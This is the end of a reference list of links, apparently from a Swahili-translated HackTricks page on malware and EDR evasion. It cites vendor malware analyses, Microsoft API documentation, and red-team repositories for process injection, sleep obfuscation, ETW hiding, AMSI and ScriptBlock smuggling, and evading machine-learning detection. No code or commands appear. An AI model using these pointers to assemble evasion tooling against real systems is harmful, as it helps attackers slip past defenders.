- [23] [Check Point Research – Chini ya Pazia Safi: Kutoka RAT hadi Builder hadi Coder](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer Anakuja Mjini: Mnyakuzi Mpya wa Taarifa Mwenye Malengo Makubwa](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Usimbuaji wa Usimbaji Fiche wa Chrome App Bound](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: Kukabiliana na Programu Hasidi ya Node.js kwa Ufuatiliaji wa API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Mrembo Aliyelala: Kuilaza Adaptix kwa Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Uwekaji Sumu wa Vigezo vya Mchakato](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Ulinzi wa Mtandao wa Orange – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Mrembo Aliyelala II: CFG, CET na Ughushi wa Stack](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ufichaji wa usingizi wa Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Kuficha Dotnet Etw Yako](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Kutumia Vibaya Chrome Remote Desktop Katika Operesheni za Red Team: Mwongozo wa Vitendo](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Kugeuza Dereva wa Urekebishaji wa Defender kuwa Zana ya Uendeshaji wa Kernel](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Msimbo mwenza wa MDSec Function Peekaboo](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: Kuunda Kazi Zinazojificha kwa Kutumia LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - Msimbo chanzo wa InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - Kazi ya CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Kuunda Mchakato wa Mtoto wenye Ingizo na Matokeo Yaliyoelekezwa Upya](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: Kuunda upya zana za C# kwa kutumia WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Kukompaila miradi ya C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Uthibitisho wa dhana wa DLLParty na msimbo wake chanzo](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Kutumia vibaya vipengele vya ndani vya thread pool kuingiza DLL bila shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Seti ya data ya benchmark ya EMBER2024 na zana za thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Kutumia EMBER2024 kutathmini vipandikizi vya timu nyekundu](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Kukwepa ugunduzi unaotegemea ujifunzaji wa mashine](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – Mfumo wa upakiaji wa .NET wa NetamLoader unaotegemea XAML](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – Orodhesho la AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – Mbinu ya IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Uchambuzi wa kiufundi wa 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Muhtasari wa tprtdll-Injection na orodha ya exports](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC ya kujidunga msimbo kwa trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC ya kudunga msimbo kutoka trusted-twin kwenye mchakato mwingine](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Ripoti ya utafiti kuhusu ScriptBlock Smuggling](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC ya PowerShell ya BC-SECURITY kuhusu ScriptBlock Smuggling](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [Maelezo ya iPurple kuhusu ScriptBlock Smuggling](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
